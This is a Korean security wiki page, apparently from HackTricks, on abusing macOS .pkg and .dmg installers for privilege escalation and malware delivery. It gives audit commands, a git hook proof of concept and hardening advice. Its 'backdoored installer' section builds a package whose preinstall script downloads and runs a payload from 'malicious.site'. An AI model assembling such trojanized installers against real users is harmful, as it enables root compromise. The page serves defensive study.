# <span class="translation-source-anchor" id="macos-installers-abuse"></span>macOS 설치 프로그램 악용

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>PKG 기본 정보

macOS **설치 프로그램 패키지** (`.pkg` 파일이라고도 함)는 macOS에서 **소프트웨어를 배포**하는 데 사용하는 파일 형식입니다. 이러한 파일은 소프트웨어를 올바르게 설치하고 실행하는 데 필요한 모든 것을 담은 **상자**와 같습니다.

패키지 파일 자체는 대상 컴퓨터에 설치될 **파일과 디렉터리의 계층 구조**를 담은 아카이브입니다. 또한 구성 파일 설정이나 이전 소프트웨어 버전 정리처럼 설치 전후에 작업을 수행하는 **스크립트**를 포함할 수도 있습니다.

### <span class="translation-source-anchor" id="package-structure"></span>패키지 구조

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**: 사용자 지정 항목(제목, 환영 문구 등) 및 스크립트/설치 확인 항목
- **PackageInfo (xml)**: 정보, 설치 요구 사항, 설치 위치, 실행할 스크립트 경로
- **Bill of materials (bom)**: 설치, 업데이트 또는 제거할 파일 목록과 파일 권한
- **Payload (gzip으로 압축된 CPIO 아카이브)**: PackageInfo의 `install-location`에 설치할 파일
- **Scripts (gzip으로 압축된 CPIO 아카이브)**: 설치 전후 스크립트 및 실행을 위해 임시 디렉터리에 압축 해제되는 추가 리소스.

### <span class="translation-source-anchor" id="decompress"></span>압축 해제

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

설치 프로그램을 직접 압축 해제하지 않고 내용을 확인하려면 무료 도구 [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/)를 사용할 수도 있습니다.

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>정적 분석을 위한 빠른 팁

분석이 목적이라면 먼저 패키지를 `Installer.app`으로 열지 **않는 것이 좋습니다**. 일부 패키지는 Installer가 열리는 즉시 코드를 실행할 수 있으므로(예: `system.run()` 또는 설치 프로그램 플러그인을 통해), 오프라인으로 추출하는 것이 대체로 더 안전한 시작 방법입니다.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>DMG 기본 정보

DMG 파일, 즉 Apple 디스크 이미지는 Apple의 macOS에서 디스크 이미지에 사용하는 파일 형식입니다. DMG 파일은 기본적으로 **마운트 가능한 디스크 이미지** (자체 파일 시스템을 포함함)로, 일반적으로 압축되고 때로는 암호화되는 원시 블록 데이터를 담고 있습니다. DMG 파일을 열면 macOS가 **실제 디스크인 것처럼 마운트**하여 내부 콘텐츠에 접근할 수 있게 합니다.

> [!CAUTION]
> 참고로 **`.dmg`** 설치 프로그램은 **지원하는 형식이 매우 다양**해, 과거에는 취약점이 포함된 일부 형식이 **커널 코드 실행**에 악용되기도 했습니다.

### <span class="translation-source-anchor" id="disk-image-structure"></span>디스크 이미지 구조

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

DMG 파일의 계층 구조는 콘텐츠에 따라 다를 수 있습니다. 하지만 애플리케이션 DMG는 대체로 다음 구조를 따릅니다.

- 최상위 수준: 디스크 이미지의 루트입니다. 보통 애플리케이션과 경우에 따라 Applications 폴더 링크가 포함됩니다.
  - 애플리케이션(.app): 실제 애플리케이션입니다. macOS에서 애플리케이션은 일반적으로 앱을 구성하는 여러 개별 파일과 폴더가 들어 있는 패키지입니다.
  - Applications 링크: macOS의 Applications 폴더로 연결되는 바로 가기입니다. 애플리케이션을 쉽게 설치할 수 있도록 제공됩니다. .app 파일을 이 바로 가기로 드래그하면 앱이 설치됩니다.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>패키지 악용을 통한 권한 상승

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>공개 디렉터리에서 실행

설치 전후 스크립트가 **`/var/tmp/Installerutil`** 같은 파일을 실행하고 공격자가 해당 파일을 바꿀 수 있다면, 설치 프로그램이 이를 호출할 때 공격자는 권한을 상승시킬 수 있습니다. 인용된 발표와 실습 자료에서는 이처럼 안전하지 않은 외부 스크립트 패턴의 여러 변형을 보여 줍니다.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

이 함수는 여러 설치 프로그램과 업데이트 프로그램이 **root 권한으로 무언가를 실행**하기 위해 호출하는 [공개 함수](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg)입니다. 이 함수는 매개변수로 **실행**할 **파일**의 **경로**를 받지만, 공격자가 이 파일을 **수정**할 수 있다면 root 권한으로 실행되는 파일을 **악용**해 **권한을 상승**시킬 수 있습니다.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

자세한 내용은 이 발표를 참조하세요: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>환경 및 셰뱅 악용

최신 PackageKit 취약점은 설치 스크립트가 공격자가 제어하는 컨텍스트를 가까이에 둔 채 **신뢰할 수 있는 root 코드**로 실행되는 경우가 많다는 점을 보여 줍니다. 공급업체 패키지를 감사할 때는 다음 항목에 특히 주의하세요:

- `#!/bin/zsh` / `#!/bin/bash` 같은 셸 인터프리터
- `sudo -u $USER`, `launchctl asuser` 같은 호출 또는 `$USER`, `$HOME`, `PATH`, `TMPDIR`나 상대 경로를 신뢰하는 모든 로직
- 사용자가 제어하는 초기화 파일이나 라이브러리를 불러올 수 있는 비셸 인터프리터

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

2024년 PackageKit root 환경 버그(사용자가 시작한 설치 중 `~/.zshenv` / `~/.bash*`가 상속되는 문제)는 [일반 macOS 권한 상승 페이지](../macos-privilege-escalation.md)를 참조하세요. 패키지가 **Apple 서명**을 받은 경우, `system_installd`에 `com.apple.rootless.install.heritable`이 포함될 수 있으므로 같은 스크립트 버그가 **SIP/TCC와 관련된 문제**가 될 수 있습니다. [SIP 페이지](../macos-security-protections/macos-sip.md)를 참조하세요.<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>상태를 유지하는 입력과 암묵적 콜백

검토 범위를 명백한 명령 삽입으로만 한정하지 마세요. root 권한으로 실행되는 `preinstall`/`postinstall`은 **설치 전에 이미 존재하던 상태**를 소비할 때마다 신뢰 경계를 넘을 수 있습니다. 예를 들어 `/tmp` 또는 `/var/tmp`의 예측 가능한 파일, 기존의 사용자 쓰기 가능 설치 트리, 구성 파일, 저장소 메타데이터 또는 나중에 `chown`에 전달되는 사용자 이름 등이 이에 해당합니다.<sup>[[9]](#references)[[10]](#references)</sup>

최근 Homebrew 설치 프로그램의 결함 두 가지는 재현 가능한 변형 사례를 보여 줍니다:

- **공격자가 선택하는 소유권:** 패키지 사용자 재정의 값은 소유자, 권한 모드, ACL, 심볼릭 링크 상태 또는 출처를 검증하지 않은 채 예측 가능한 `/var/tmp/.homebrew_pkg_user.plist`에서 읽혔습니다. 권한이 낮은 사용자가 자신의 계정을 선택하면, 나중에 root 권한으로 실행되는 `postinstall`이 Homebrew 트리와 캐시의 소유권을 재귀적으로 해당 계정에 이전할 수 있었습니다. 이는 셸 삽입이 아니라 권한 할당 결함이었습니다.<sup>[[9]](#references)</sup>
- **기존 트리에서의 도구 콜백:** 루트 권한으로 실행되는 `postinstall`이 일반 사용자에게 의도적으로 쓰기 권한을 부여한 설치 환경에서 `git checkout`을 실행했습니다. 따라서 실행 가능한 `.git/hooks/post-checkout`을 심으면 이후 GUI/MDM 패키지 업그레이드가 루트 권한 코드 실행으로 이어졌습니다. Intel 경로에서는 패키지에 포함된 `.git` 디렉터리를 기존 저장소에 병합하면서 공격자가 추가한 훅도 그대로 남았습니다.<sup>[[10]](#references)</sup>

두 번째 원시 기능은 승인된 테스트 중 쉽게 모델링할 수 있습니다. 취약한 권한 상승 설치 프로그램이 나중에 훅을 실행할 수 있는 Git 작업을 수행할 때만 트리거됩니다.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

중첩된 패키지를 풀고 공격자가 제어할 수 있는 모든 원본을 권한 상승 대상과 연결해 보세요. 직접 실행뿐 아니라 파서, 소유권 변경, 플러그인/훅 메커니즘이 있는 도구도 검색하세요.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

보안을 강화하려면 권한 상승에 사용되는 입력을 root 소유의 스테이징 디렉터리로 옮기고, 사용 직전에 각 경로를 검증하세요(일반 파일인지, 예상한 소유자/모드인지, 안전하지 않은 ACL이 없는지, 심볼릭 링크를 따라가지 않는지 확인). 신뢰할 수 없는 사용자 계정의 소유권을 재귀적으로 변경하지 마세요. 기존 트리에서 Git을 실행해야 한다면 콜백을 명시적으로 비활성화하거나(예: `git -c core.hooksPath=/dev/null ...`), Git을 실행하기 전에 저장소 메타데이터를 원자적으로 교체하세요.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>마운트를 통한 실행

설치 프로그램이 `/tmp/fixedname/bla/bla`에 쓰는 경우, noowners 옵션으로 `/tmp/fixedname`에 **마운트를 생성**하면 **설치 중에 파일을 임의로 수정**하여 설치 프로세스를 악용할 수 있습니다.

예를 들어 **CVE-2021-26089**는 **주기적으로 실행되는 스크립트를 덮어써** 루트 권한으로 코드를 실행할 수 있었습니다. 자세한 내용은 다음 발표를 참조하세요: [**OBTS v4.0: "Mount(ain) of Bugs" - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>악성코드로서의 pkg

### <span class="translation-source-anchor" id="empty-payload"></span>빈 페이로드

스크립트 내 악성코드 외에는 실제 페이로드가 전혀 없어도 **`.pkg`** 파일을 생성하고 **설치 전후 스크립트**를 넣을 수 있습니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>Distribution XML의 JS

패키지의 **distribution xml** 파일에 **`<script>`** 태그를 추가하면 해당 코드가 실행되며, **`system.run`** 을 사용해 **명령을 실행**할 수 있습니다:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

배포 패키지에서는 일반적으로 최상위 `Distribution` 파일에서 외부 스크립트를 활성화해야 하며, 예를 들어 `allow-external-scripts="true"`를 설정해야 합니다. 따라서 `preinstall` / `postinstall`만 검토해서는 충분하지 않습니다. **Distribution XML 자체**에 `installation-check` / `volume-check` 훅과 `system.run()` / `system.runOnce()`을 직접 실행하는 경로가 들어갈 수 있습니다.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>백도어가 삽입된 설치 프로그램

dist.xml 안에 스크립트와 JS 코드를 넣은 악성 설치 프로그램

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [DEF CON 27 - 패키지 풀어보기: macOS 설치 프로그램 패키지 내부와 일반적인 보안 결함 살펴보기](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: "macOS 설치 프로그램의 거친 세계" - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - 패키지 풀어보기: macOS 설치 프로그램 패키지 내부 살펴보기](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – macOS 레드팀 활동: 설치 패키지 악용](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: macOS PackageKit 권한 상승](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Apple 서명 패키지로 SIP 무력화하기](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: "버그의 산" - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - macOS에서 설치 프로그램 1,000개로 죽음에 이르기, 그리고 모든 것이 고장 났다!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Homebrew macOS 설치 프로그램은 사용자가 제어하는 package-user plist를 신뢰한다](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [macOS PKG postinstall의 Git 훅을 통한 루트 코드 실행](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
